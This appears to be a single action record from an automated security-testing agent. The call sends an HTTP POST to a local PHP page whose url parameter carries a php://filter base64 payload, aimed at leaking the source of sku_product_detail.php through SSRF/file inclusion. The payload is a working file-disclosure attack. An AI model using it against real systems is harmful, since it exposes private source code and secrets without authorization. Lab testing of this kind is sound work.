# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try to read PHP source via php://filter on sku_url.php to get source code for analysis","directly_call_identifier":"ssrf_php_filter_source_leak","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dsku_product_detail.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

